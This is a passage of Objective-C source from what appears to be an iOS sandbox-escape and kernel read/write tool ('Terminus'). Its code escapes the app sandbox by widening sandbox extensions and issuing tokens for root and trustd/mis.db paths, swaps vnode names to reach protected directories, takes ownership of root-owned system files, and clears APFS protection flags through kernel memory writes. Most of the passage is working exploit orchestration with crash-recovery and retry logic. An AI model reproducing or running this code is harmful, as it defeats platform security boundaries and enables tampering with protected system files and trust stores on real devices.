            [VSKernelLock() unlock];
        }
        if (!gTrustdWindowOpenNow && gTrustdWindowKernelHeld) {
            gTrustdWindowKernelHeld = NO;
            [VSKernelLock() lock];
            if (krw_is_ready()) {
                int closed = krw_deinit();
                VSNote([NSString stringWithFormat:
                    @"trustd window kernel krw_deinit=%d", closed]);
            }
            [VSKernelLock() unlock];
        }
    }
    [lock unlock];
    [lock unlock];
}

NSString *vesper_trustd_window_error(void) {
    return VSGetTrustdWindowError();
}

bool vesper_trustd_window_active(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    // Depth alone only means an operation asked for the window; the mirror
    // path exemption is valid only while the vnode name is actually swapped.
    bool active = gTrustdWindowOpenNow;
    [lock unlock];
    return active;
}

static int VSSandboxEscapeLocked(void) {
    @autoreleasepool {
        if (gWindowOpenNow || gTrustdWindowOpenNow) {
            NSString *message =
                @"Stopped: a path window is active; finish the operation before running sandbox escape.";
            VSSetWindowError(message);
            VSRecordStatus(message);
            VSNote(message);
            return -12;
        }
        if (!vesper_build_supported()) {
            NSString *message =
                @"Terminus supports arm64e iPhones/iPads on iOS 27.0–27.2.1 release builds (24A/24B) only.";
            VSRecordStatus(message);
            return -11;
        }
        NSURL *attemptsURL = VSStateURL(kAttemptsFile);
        NSString *stamp = VSAttemptStamp();
        NSString *bootTag = VSBootTag();
        NSInteger panics = VSInterruptedRunCount();
        if (panics >= kMaximumPanics) {
            NSString *message = [NSString stringWithFormat:
                @"Disabled: the device restarted during the exploit %ld times "
                @"in a row. Tap Reset attempts, reboot, wait two minutes, then retry.",
                (long)panics];
            VSRecordStatus(message);
            return -10;
        }
        // The sandbox may already have become live after this call waited on
        // the lock; skip the kernel bring-up in that case. A stale
        // crash-recovery record still needs the kernel repair path below.
        if (!VSValidBootRecord(kWindowOriginalFile) &&
            !VSValidBootRecord(kTrustdWindowOriginalFile) &&
            VSSandboxAllowsProtectedWrites()) {
            VSRemoveStateFile(kAttemptsFile);
            VSNoteFailure(NO);
            VSRecordStatus(@"OK: sandbox access already active");
            VSNote(@"Sandbox access is already live; skipping Terminus bring-up.");
            return 0;
        }
        void (^arm)(BOOL) = ^(BOOL armed) {
            if (armed) {
                NSData *payload = [[NSString stringWithFormat:@"%ld %@ %@\n",
                    (long)panics, stamp, bootTag]
                    dataUsingEncoding:NSUTF8StringEncoding];
                if (payload) {
                    VSWriteStateFileDurable(kAttemptsFile, payload);
                }
            } else {
                [NSFileManager.defaultManager removeItemAtURL:attemptsURL
                                                        error:nil];
            }
        };

        NSDate *lastStart = [[NSFileManager.defaultManager
            attributesOfItemAtPath:attemptsURL.path error:nil]
            fileModificationDate];
        double sinceLast = lastStart ? -lastStart.timeIntervalSinceNow : 1e9;
        if (sinceLast >= 0 && sinceLast < kRetryCooldownSeconds) {
            double wait = kRetryCooldownSeconds - sinceLast;
            VSNote([NSString stringWithFormat:
                @"Previous run did not finish; waiting %.0f s for memory to settle.",
                wait]);
            usleep((useconds_t)(wait * 1e6));
        }
        double sinceBoot = VSSecondsSinceBoot();
        if (sinceBoot < kBootCooldownSeconds) {
            double wait = kBootCooldownSeconds - sinceBoot;
            VSNote([NSString stringWithFormat:
                @"%.0f s since boot; waiting %.0f s for the system to settle.",
                sinceBoot, wait]);
            usleep((useconds_t)(wait * 1e6));
        }
        arm(YES);

        // Closing the app during the kernelcache download is not a crash:
        // the panic counter is off for exactly that phase.
        krw_log_block_t logger = ^(NSString *line) {
            VSNote(line);
            if ([line containsString:@"KASLR KERNELCACHE downloading"]) {
                arm(NO);
            } else if ([line containsString:@"KASLR KERNELCACHE downloaded"] ||
                       [line containsString:@"KASLR KERNELCACHE download failed"]) {
                arm(YES);
            }
        };

        VSNote([NSString stringWithFormat:@"Bringing up Terminus for %@ %@…",
            VSSysctlString("hw.machine") ?: @"?",
            VSSysctlString("kern.osversion") ?: @"?"]);
        int status = krw_init(logger);
        if (status == KRWStatusSlideStaged) status = krw_init(logger);
        if (status != KRWStatusOK) {
            NSString *reason = krw_last_error() ?: @"";
            BOOL retryable = !reason.length ||
                (![reason hasPrefix:@"KPF:"] &&
                 ![reason containsString:@"kernelcache"]);
            NSString *hint = @"";
            if (VSNoteFailure(retryable) >= 2) {
                hint = @" Reboot, wait about two minutes after unlocking, then retry.";
            }
            VSRecordStatus([NSString stringWithFormat:
                @"Terminus init failed (%d): %@%@", status, reason, hint]);
            VSRemoveStateFile(kAttemptsFile);
            return -1;
        }

        // Repair a stale path window before anything probes protected paths
        // (a swapped directory name can make probes look writable). If the
        // repair fails, stop before issuing tokens or probing while the
        // directory still carries the stand-in name.
        if (VSValidBootRecord(kWindowOriginalFile) ||
            VSValidBootRecord(kTrustdWindowOriginalFile)) {
            NSString *recoverErr = nil;
            if (!VSRecoverStalePathWindow(&recoverErr)) {
                int closed = krw_deinit();
                VSRemoveStateFile(kAttemptsFile);
                NSString *detail = recoverErr.length
                    ? [NSString stringWithFormat:@" (%@)", recoverErr] : @"";
                NSString *message = [NSString stringWithFormat:
                    @"Stopped: a path-window swap left by an earlier run could not be restored%@. The original pointer is kept in Documents; reboot and retry.",
                    detail];
                VSRecordStatus(message);
                VSNote([NSString stringWithFormat:@"%@ (krw_deinit=%d)",
                    message, closed]);
                return -4;
            }
        }

        NSString *failure = nil;
        // Widen this process's real read-write extension in place by clearing
        // only its length with the zero carrier (no cred/label/list writes
        // and no unsigned-max write on the small heap record), issue tokens
        // for "/", "/private/var" and the exact mis.db directory while it is
        // active, and release the widened record. VSConsumeTokens() below
        // consumes the tokens in this process and they are cached per boot for
        // later launches; if no token can be issued, the widened own handle
        // stays active as a fallback.
        // Tokenize existing directories and the mirror stand-ins, not just
        // exact files: extension issuance fails for a missing path (for
        // example the transient .valid_replace flag or a sidecar), and
        // while the trustd window is active the sandbox sees the mirror
        // path (/private/var/mobile/trustd or /private/var/tmp/trustd).
        NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
            @[@"/", @"/private/var", kTrustdStandInPath, kWindowStandIn,
              kProtectedPath, kTrustdParentPath, kTrustdPath,
              kTrustdPrivatePath, kTrustdDBPath, kTrustdOCSPPath],
            logger, &failure);
        VSRemoveStateFile(kAttemptsFile);
        if (!tokens) {
            int closed = krw_deinit();
            VSNote([NSString stringWithFormat:@"krw_deinit=%d", closed]);
            NSInteger failures = VSNoteFailure(YES);
            NSString *hint = failures >= 2
                ? @" Reboot, wait about two minutes after unlocking, then retry."
                : @"";
            VSRecordStatus([NSString stringWithFormat:@"No sandbox bypass: %@%@",
                failure ?: @"unknown", hint]);
            return -2;
        }

        NSString *boot = VSBootIdentity();
        if (boot.length && tokens.count) {
            NSDictionary *tokenRecord = @{
                @"boot": boot, @"tokens": tokens,
                @"stamp": VSAttemptStamp(), @"build": VSAppBuildTag()
            };
            NSData *tokenData = [NSPropertyListSerialization
                dataWithPropertyList:tokenRecord
                              format:NSPropertyListXMLFormat_v1_0
                             options:0
                               error:nil];
            if (tokenData) {
                VSWriteStateFileDurable(kTokensFile, tokenData);
            }
        }
        BOOL anyConsumed = NO, pathWindowOnly = NO;
        BOOL escaped = VSConsumeTokens(tokens, &anyConsumed, &pathWindowOnly);
        if (!escaped && pathWindowOnly) {
            // Tokens are live and cover /private/var/mobile, but the
            // ProvisioningProfiles directory itself is denied. Test the
            // directory-vnode path window while the kernel session is still
            // active and persist the validated window directory for mis.db
            // operations. The window is restored before returning here.
            NSString *probeWindowError = nil;
            int established = VSEstablishWindowLocked(NO, &probeWindowError);
            if (established == 1) {
                VSNote(@"Path window validated for ProvisioningProfiles writes.");
                escaped = VSSandboxAllowsProtectedWrites();
            } else if (established < 0) {
                VSNote([NSString stringWithFormat:
                    @"Path window fallback failed: %@",
                    probeWindowError ?: @"unknown"]);
            }
        }
        int closed = -1;
        if (gWindowOpenNow || gWindowDepth > 0) {
            gWindowKernelHeld = YES;
            VSNote(@"sandbox escape: keeping kernel session active for open path window");
        } else {
            closed = krw_deinit();
            VSNote([NSString stringWithFormat:@"krw_deinit=%d", closed]);
        }
        VSNoteFailure(!escaped);
        if (!escaped && !anyConsumed) VSRemoveStateFile(kTokensFile);
        NSString *probe = VSSandboxProbeSummary();
        VSNote([NSString stringWithFormat:@"Sandbox probes: %@", probe]);
        if (escaped) {
            VSRecordStatus([NSString stringWithFormat:
                @"OK: sandbox tokens live; protected write probes: %@", probe]);
        } else {
            VSRecordStatus([NSString stringWithFormat:
                @"Sandbox extension widened but probes failed (tokens=%lu): %@",
                (unsigned long)tokens.count, probe]);
        }
        return escaped ? 0 : -3;
    }
}

int vesper_sandbox_escape(void) {
    // Lock order everywhere is window lock, then kernel lock. Holding the
    // window lock makes the open-window decision race-free and prevents a
    // concurrent mis.db operation from having its kernel session torn down.
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    [windowLock lock];
    [VSKernelLock() lock];
    int result = VSSandboxEscapeLocked();
    [VSKernelLock() unlock];
    [windowLock unlock];
    return result;
}

// MARK: - APFS ownership (root/immutable system files)

NSString *vesper_ownership_error(void) {
    @synchronized ([NSFileManager class]) {
        return [gOwnershipError copy] ?: @"";
    }
}

bool vesper_ownership_guard_tripped(void) {
    NSString *saved = [[NSString
        stringWithContentsOfURL:VSStateURL(@".terminus_own_attempt")
                       encoding:NSUTF8StringEncoding error:nil]
        stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
    return saved.length > 0 && ![saved isEqualToString:VSBootTag()];
}

void vesper_reset_ownership_guard(void) {
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    [windowLock lock];
    [VSKernelLock() lock];
    VSRemoveStateFile(@".terminus_own_attempt");
    VSSetOwnershipError(nil);
    VSSetFlagsError(nil);
    [VSKernelLock() unlock];
    [windowLock unlock];
}

// Ownership changes write to kernel heap objects. If the device goes down
// during one, the marker survives into the next boot and ownership changes
// stay off until the user resets attempts (or deletes the marker file).
static int VSChangeOwnership(NSArray<NSString *> *paths, uid_t owner,
                             gid_t group) {
    if (![paths isKindOfClass:NSArray.class] || !paths.count) return 0;
    if (!vesper_build_supported()) {
        NSString *message =
            @"Ownership changes require a supported arm64e iOS 27.0–27.2.1 release build.";
        VSSetOwnershipError(message);
        VSNote(message);
        return -1;
    }
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    [windowLock lock];
    [VSKernelLock() lock];
    int result = -1;
    @autoreleasepool {
        NSURL *markerURL = VSStateURL(@".terminus_own_attempt");
        NSString *bootTag = VSBootTag();
        NSString *saved = [[NSString stringWithContentsOfURL:markerURL
            encoding:NSUTF8StringEncoding error:nil]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (saved.length && ![saved isEqualToString:bootTag]) {
            NSString *message =
                @"Ownership changes are paused: the device restarted during "
                @"an ownership change. Tap Reset attempts (or delete "
                @"Documents/.terminus_own_attempt) to enable them again.";
            VSSetOwnershipError(message);
            VSNote(message);
            [VSKernelLock() unlock];
            [windowLock unlock];
            return -1;
        }
        krw_log_block_t logger = ^(NSString *line) {
            VSNote(line);
        };
        // Bring-up can download/parse the kernelcache and take a while. Only
        // arm the restart marker once kernel R/W is ready, right before the
        // APFS inode writes; a kill during bring-up must not look like a
        // mid-write panic and pause ownership on the next boot.
        BOOL kernelWasReady = krw_is_ready();
        int status = kernelWasReady ? KRWStatusOK : krw_init(logger);
        if (!kernelWasReady && status == KRWStatusSlideStaged) {
            status = krw_init(logger);
        }
        BOOL initializedKernel = !kernelWasReady && status == KRWStatusOK;
        if (status == KRWStatusOK) {
            NSData *markerData = [bootTag dataUsingEncoding:NSUTF8StringEncoding];
            BOOL marked = markerData != nil &&
                VSWriteStateFileDurable(@".terminus_own_attempt", markerData);
            if (!marked) {
                NSString *message = @"Could not arm the ownership restart guard; no files were changed.";
                VSSetOwnershipError(message);
                VSNote(message);
                BOOL windowActive = gWindowOpenNow || gTrustdWindowOpenNow;
                if (initializedKernel) {
                    if (gTrustdWindowOpenNow) gTrustdWindowKernelHeld = YES;
                    else if (gWindowOpenNow) gWindowKernelHeld = YES;
                }
                if (initializedKernel && !windowActive) {
                    int closed = krw_deinit();
                    VSNote([NSString stringWithFormat:@"krw_deinit=%d", closed]);
                } else if (windowActive) {
                    VSNote(@"ownership: keeping window kernel session active");
                } else {
                    VSNote(@"ownership: keeping existing kernel session active");
                }
                [VSKernelLock() unlock];
                [windowLock unlock];
                return -1;
            }
            NSString *failure = nil;
            NSArray<NSString *> *changed = krw_apfs_take_ownership(
                paths, owner, group, logger, &failure);
            BOOL windowActive = gWindowOpenNow || gTrustdWindowOpenNow;
            if (initializedKernel) {
                if (gTrustdWindowOpenNow) gTrustdWindowKernelHeld = YES;
                else if (gWindowOpenNow) gWindowKernelHeld = YES;
            }
            if (initializedKernel && !windowActive) {
                int closed = krw_deinit();
                VSNote([NSString stringWithFormat:
                    @"ownership: %lu of %lu path(s) changed, krw_deinit=%d%@",
                    (unsigned long)changed.count, (unsigned long)paths.count,
                    closed, failure ? [@", " stringByAppendingString:failure] : @""]);
            } else {
                VSNote([NSString stringWithFormat:
                    @"ownership: %lu of %lu path(s) changed, keeping %@"
                    @"kernel session active%@",
                    (unsigned long)changed.count, (unsigned long)paths.count,
                    windowActive ? @"window " : @"existing ",
                    failure ? [@", " stringByAppendingString:failure] : @""]);
            }
            // Journal changed paths before disarming the restart guard, and
            // only disarm it after the journal is verified on disk. If the
            // journal cannot be written, keep the marker armed so a restart
            // pauses ownership instead of silently forgetting the change.
            BOOL journalOK = YES;
            if (changed.count) {
                NSURL *journalURL = VSStateURL(@"terminus_owned.txt");
                NSMutableString *journal = [([NSString
                    stringWithContentsOfURL:journalURL
                    encoding:NSUTF8StringEncoding error:nil] ?: @"")
                    mutableCopy];
                for (NSString *path in changed) {
                    [journal appendFormat:@"%@ %@\n", NSDate.date, path];
                }
                NSString *expected = [journal copy];
                NSData *journalData = [expected dataUsingEncoding:NSUTF8StringEncoding];
                journalOK = journalData != nil &&
                    VSWriteStateFileDurable(@"terminus_owned.txt", journalData);
                if (journalOK) {
                    NSString *readBack = [NSString
                        stringWithContentsOfURL:journalURL
                        encoding:NSUTF8StringEncoding error:nil];
                    journalOK = [readBack isEqualToString:expected];
                }
                if (!journalOK) {
                    NSString *journalMessage = [NSString stringWithFormat:
                        @"Could not write the ownership journal (terminus_owned.txt); "
                        @"the restart guard stays armed. Changed paths: %@",
                        [changed componentsJoinedByString:@", "]];
                    failure = failure
                        ? [failure stringByAppendingFormat:@"; %@", journalMessage]
                        : journalMessage;
                    VSNote(journalMessage);
                }
            }
            if (journalOK) {
                [NSFileManager.defaultManager removeItemAtURL:markerURL error:nil];
            }
            if (failure) {
                VSSetOwnershipError(failure);
            } else {
                VSSetOwnershipError(nil);
            }
            result = failure && !changed.count ? -1 : (int)changed.count;
        } else {
            NSString *message = [NSString stringWithFormat:
                @"krw_init failed (%d) for ownership: %@", status,
                krw_last_error() ?: @"unknown error"];
            VSSetOwnershipError(message);
            VSNote(message);
        }
    }
    [VSKernelLock() unlock];
    [windowLock unlock];
    return result;
}

int vesper_take_ownership(NSArray<NSString *> *paths) {
    return VSChangeOwnership(paths, getuid(), (gid_t)-1);
}

int vesper_restore_ownership(NSArray<NSString *> *paths, uid_t owner,
                             gid_t group) {
    return VSChangeOwnership(paths, owner, group);
}

NSString *vesper_last_status(void) {
    @synchronized ([NSFileManager class]) {
        return gLastStatus.length ? gLastStatus : @"Access not prepared.";
    }
}

bool vesper_has_sandbox_access(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    bool allowed = VSSandboxAllowsProtectedWrites();
    [lock unlock];
    return allowed;
}

NSString *vesper_sandbox_probe_summary(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    NSString *summary = VSSandboxProbeSummary();
    [lock unlock];
    return summary;
}

void vesper_reset_attempts(void) {
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    [windowLock lock];
    [VSKernelLock() lock];
    VSRemoveStateFile(kAttemptsFile);
    VSRemoveStateFile(kFailuresFile);
    VSRecordStatus(@"Attempt counters reset");
    [VSKernelLock() unlock];
    [windowLock unlock];
}


// MARK: - APFS BSD flags (protected/data-vault inodes)

NSString *vesper_flags_error(void) {
    @synchronized ([NSFileManager class]) {
        return [gFlagsError copy] ?: @"";
    }
}

// Arm the same restart guard as ownership changes, then run one kernel R/W
// mutation block. The block records changed paths and a failure string in
// `state`. Returns YES only when the block succeeded, wrote its journal entry
// for changed paths, and disarmed the guard.
static BOOL VSRunFlagChange(NSString *journalSuffix,
                            NSString *journalDescription,
                            NSMutableDictionary<NSString *, id> *state,
                            BOOL (^body)(void)) {
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    [windowLock lock];
    [VSKernelLock() lock];
    BOOL result = NO;
    @autoreleasepool {
        NSURL *markerURL = VSStateURL(@".terminus_own_attempt");
        NSString *bootTag = VSBootTag();
        NSString *saved = [[NSString stringWithContentsOfURL:markerURL
            encoding:NSUTF8StringEncoding error:nil]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (saved.length && ![saved isEqualToString:bootTag]) {
            NSString *message =
                @"APFS flag changes are paused: the device restarted during "
                @"an APFS inode change. Tap Reset attempts (or delete "
                @"Documents/.terminus_own_attempt) to enable them again.";
            VSSetFlagsError(message);
            VSNote(message);
            [VSKernelLock() unlock];
            [windowLock unlock];
            return NO;
        }
        krw_log_block_t logger = ^(NSString *line) { VSNote(line); };
        BOOL kernelWasReady = krw_is_ready();
        int status = kernelWasReady ? KRWStatusOK : krw_init(logger);
        if (!kernelWasReady && status == KRWStatusSlideStaged) {
            status = krw_init(logger);
        }
        BOOL initializedKernel = !kernelWasReady && status == KRWStatusOK;
        if (status != KRWStatusOK) {
            NSString *message = [NSString stringWithFormat:
                @"krw_init failed (%d) for APFS flags: %@", status,
                krw_last_error() ?: @"unknown error"];
            VSSetFlagsError(message);
            VSNote(message);
            [VSKernelLock() unlock];
            [windowLock unlock];
            return NO;
        }
        NSData *markerData = [bootTag dataUsingEncoding:NSUTF8StringEncoding];
        BOOL marked = markerData != nil &&
            VSWriteStateFileDurable(@".terminus_own_attempt", markerData);
        if (!marked) {
            NSString *message =
                @"Could not arm the APFS restart guard; no flags were changed.";
            VSSetFlagsError(message);
            VSNote(message);
            if (initializedKernel) {
                if (gTrustdWindowOpenNow) gTrustdWindowKernelHeld = YES;
                else if (gWindowOpenNow) gWindowKernelHeld = YES;
                else {
                    int closed = krw_deinit();
                    VSNote([NSString stringWithFormat:@"krw_deinit=%d", closed]);
                }
            }
            [VSKernelLock() unlock];
            [windowLock unlock];
            return NO;
        }
        BOOL ok = body();
        BOOL bodyOK = ok;
        NSArray<NSString *> *changedPaths =
            [state[@"changed"] isKindOfClass:NSArray.class]
                ? state[@"changed"] : @[];
        NSString *bodyFailure = [state[@"failure"] isKindOfClass:NSString.class]
            ? state[@"failure"] : nil;
        BOOL windowActive = gWindowOpenNow || gTrustdWindowOpenNow;
        if (initializedKernel) {
            if (gTrustdWindowOpenNow) gTrustdWindowKernelHeld = YES;
            else if (gWindowOpenNow) gWindowKernelHeld = YES;
        }
        if (initializedKernel && !windowActive) {
            int closed = krw_deinit();
            VSNote([NSString stringWithFormat:
                @"flags: %@ %@, krw_deinit=%d", journalDescription,
                ok ? @"ok" : @"FAILED", closed]);
        } else {
            VSNote([NSString stringWithFormat:
                @"flags: %@ %@, keeping %@kernel session active",
                journalDescription, ok ? @"ok" : @"FAILED",
                windowActive ? @"window " : @"existing "]);
        }
        BOOL journalOK = YES;
        if (ok && changedPaths.count) {
            NSURL *journalURL = VSStateURL(@"terminus_owned.txt");
            NSMutableString *journal = [([NSString
                stringWithContentsOfURL:journalURL
                encoding:NSUTF8StringEncoding error:nil] ?: @"")
                mutableCopy];
            for (NSString *path in changedPaths) {
                if (![path isKindOfClass:NSString.class] || !path.length) continue;
                [journal appendFormat:@"%@ %@ %@\n", NSDate.date, path,
                    journalSuffix ?: @"flags"];
            }
            NSString *expected = [journal copy];
            NSData *journalData = [expected dataUsingEncoding:NSUTF8StringEncoding];
            journalOK = journalData != nil &&
                VSWriteStateFileDurable(@"terminus_owned.txt", journalData);
            if (journalOK) {
                NSString *readBack = [NSString
                    stringWithContentsOfURL:journalURL
                    encoding:NSUTF8StringEncoding error:nil];
                journalOK = [readBack isEqualToString:expected];
            }
            if (!journalOK) {
                NSString *journalMessage = [NSString stringWithFormat:
                    @"Could not write the ownership journal (terminus_owned.txt); "
                    @"the restart guard stays armed. Changed paths: %@",
                    [changedPaths componentsJoinedByString:@", "]];
                NSString *combined = bodyFailure.length
                    ? [bodyFailure stringByAppendingFormat:@"; %@", journalMessage]
                    : journalMessage;
                if (state[@"failure"] == nil || combined.length) {
                    state[@"failure"] = combined;
                }
                VSNote(journalMessage);
                ok = NO;
            }
        }
        if (!ok && bodyFailure.length && state[@"failure"] == nil) {
            state[@"failure"] = bodyFailure;
        }
        if (journalOK && (ok || changedPaths.count == 0)) {
            // Body failed before any write (or succeeded and journaled): the
            // guard no longer needs to stay armed. A failed mutation that
            // might have changed an inode keeps it armed.
            NSError *removeError = nil;
            if (![NSFileManager.defaultManager removeItemAtURL:markerURL
                                                        error:&removeError]) {
                VSNote([NSString stringWithFormat:
                    @"flags: could not disarm restart guard: %@",
                    removeError.localizedDescription ?: @"unknown error"]);
            }
            result = ok;
        } else if (bodyOK && !journalOK) {
            // The inode mutation succeeded; return its details so the caller
            // can retain/restore metadata, but keep the guard armed because
            // the journal could not be verified.
            result = YES;
        } else {
            result = NO;
        }
        if (!ok) {
            NSString *message = [state[@"failure"] isKindOfClass:NSString.class]
                ? state[@"failure"] : nil;
            if (!message.length) message = journalDescription
                ? [journalDescription stringByAppendingString:@" failed"] : @"APFS flag change failed";
            VSSetFlagsError(message);
        }
    }
    [VSKernelLock() unlock];
    [windowLock unlock];
    return result;
}

NSDictionary<NSString *, NSDictionary<NSString *, NSNumber *> *> *
vesper_clear_apfs_blocking_flags(NSArray<NSString *> *paths) {
    VSSetFlagsError(nil);
    if (![paths isKindOfClass:NSArray.class] || !paths.count) return @{};
    if (!vesper_build_supported()) {
        NSString *message =
            @"APFS flag changes require a supported arm64e iOS 27.0–27.2.1 release build.";
        VSSetFlagsError(message);
        VSNote(message);
        return nil;
    }
    __block NSString *failure = nil;
    __block NSDictionary<NSString *, NSDictionary<NSString *, NSNumber *> *> *details = nil;
    NSMutableDictionary<NSString *, id> *state = [NSMutableDictionary dictionary];
    BOOL ok = VSRunFlagChange(@"flags-cleared", @"blocking flag clear", state,
        ^BOOL(void) {
            details = krw_apfs_clear_blocking_flags(paths, ^(NSString *line) {
                VSNote(line);
            }, &failure);
            state[@"changed"] = details ? details.allKeys : @[];
            if (failure.length) state[@"failure"] = failure;
            return details != nil;
        });
    if (ok) return details;
    return nil;
}

BOOL vesper_set_apfs_flags(NSString *path, uint32_t flags) {
    VSSetFlagsError(nil);
    if (![path isKindOfClass:NSString.class] || !path.length) return NO;
    if (!vesper_build_supported()) {
        VSSetFlagsError(
            @"APFS flag changes require a supported arm64e iOS 27.0–27.2.1 release build.");
        return NO;
    }
    __block NSString *failure = nil;
    NSMutableDictionary<NSString *, id> *state = [NSMutableDictionary dictionary];
    BOOL ok = VSRunFlagChange(
        [NSString stringWithFormat:@"flags=0x%x", flags],
        [NSString stringWithFormat:@"set %@ flags=0x%x", path, flags],
        state,
        ^BOOL(void) {
            BOOL changed = NO;
            BOOL ok = krw_apfs_set_flags(path, flags, &changed,
                ^(NSString *line) { VSNote(line); }, &failure);
            state[@"changed"] = (changed ? @[path] : @[]);
            if (failure.length) state[@"failure"] = failure;
            return ok;
        });
    if (ok) return YES;
    return NO;
}
